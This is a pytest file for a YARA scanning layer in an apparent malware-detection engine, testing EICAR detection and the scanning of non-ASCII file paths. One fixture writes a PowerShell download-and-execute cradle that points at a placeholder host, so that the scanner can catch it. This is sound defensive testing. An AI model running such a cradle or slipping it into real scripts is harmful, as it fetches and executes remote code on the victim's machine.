from engine.yara_layer import YaraLayer


def test_eicar_matches(cfg, eicar_file):
    r = YaraLayer(cfg.rules_dir).scan(eicar_file)
    assert r.hit
    assert "EICAR_Test_File" in r.detail
    assert r.meta["max_severity"] == "high"


def test_text_file_does_not_match(cfg, tmp_path):
    p = tmp_path / "note.txt"
    p.write_text("just a note")
    assert not YaraLayer(cfg.rules_dir).scan(p).hit


def test_rule_file_is_not_plaintext_eicar(cfg):
    assert b"EICAR-STANDARD" not in (cfg.rules_dir / "eicar.yar").read_bytes()


def test_non_ascii_path_is_still_scanned(cfg, tmp_path):
    p = tmp_path / "r\u00e9sum\u00e9 \u6587.ps1"
    p.write_text("(New-Object Net.WebClient).DownloadString('http://example.invalid') | IEX")
    layer = YaraLayer(cfg.rules_dir)
    assert layer.scan(p).hit  # read from disk
    assert layer.scan(p, p.read_bytes()).hit
